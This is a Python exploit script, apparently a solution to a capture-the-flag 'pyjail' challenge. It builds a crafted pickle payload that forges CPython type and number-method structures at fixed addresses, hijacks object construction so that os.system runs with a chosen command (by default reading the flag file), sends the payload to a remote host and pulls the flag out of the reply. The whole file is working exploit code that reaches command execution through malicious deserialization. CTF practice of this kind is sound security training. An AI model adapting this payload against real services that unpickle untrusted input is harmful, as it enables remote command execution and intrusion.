#!/usr/bin/env python3
import re
import socket
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "challs.pyjail.club"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 23264
CMD = sys.argv[3] if len(sys.argv) > 3 else "cat /f*"

# Fixed addresses in the challenge's static, non-PIE CPython.
ALIGN_TRAMPOLINE = 0x5B1C8C
OS_SYSTEM_INNER = 0x54D7D5


def global_(module, name):
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def short_unicode(value):
    value = value.encode()
    assert len(value) < 256
    return b"\x8c" + bytes([len(value)]) + value


def binbytes(value):
    return b"B" + struct.pack("<I", len(value)) + value


def payload(command):
    # N is interpreted as a fake PyNumberMethods table. PyBytesObject data starts
    # at +0x20, so these become N+0x80 and N+0x108 respectively.
    n = bytearray(0x100)
    struct.pack_into("<Q", n, 0x60, OS_SYSTEM_INNER)
    struct.pack_into("<Q", n, 0xE8, ALIGN_TRAMPOLINE)

    p = b"\x80\x02"
    p += global_("builtins", "range") + b"q\x00"
    p += short_unicode(command) + b"q\x01" + b"0"
    p += binbytes(n) + b"q\x02" + b"0"

    # Fake PyTypeObject T:
    #   T+0x60 -> tuple item 9  -> N
    #   T+0xa8 -> tuple item 18 -> static range address, whose bit 24 is clear
    p += b"("
    for i in range(19):
        if i == 9:
            p += b"h\x02"
        elif i == 18:
            p += b"h\x00"
        else:
            p += b"K\x00"
    p += b"tq\x03" + b"0"

    # A list used where range_new expects a tuple:
    #   list+0x10 = 2
    #   list+0x18 = ob_item
    # ob_item is treated as an object and ob_item[1] (T) as its type.
    p += b"](" + b"h\x01" + b"h\x03" + b"e"
    p += b"}\x92."  # EMPTY_DICT, NEWOBJ_EX, STOP
    return p


with socket.create_connection((HOST, PORT), timeout=8) as sock:
    sock.settimeout(2)
    try:
        sock.recv(4096)
    except TimeoutError:
        pass
    sock.sendall(payload(CMD).hex().encode() + b"\n")

    output = b""
    sock.settimeout(8)
    try:
        while chunk := sock.recv(4096):
            output += chunk
    except (TimeoutError, ConnectionResetError):
        pass

sys.stdout.buffer.write(output)
if match := re.search(rb"jail\{[^}]+\}", output):
    print(f"[+] {match.group().decode()}", file=sys.stderr)
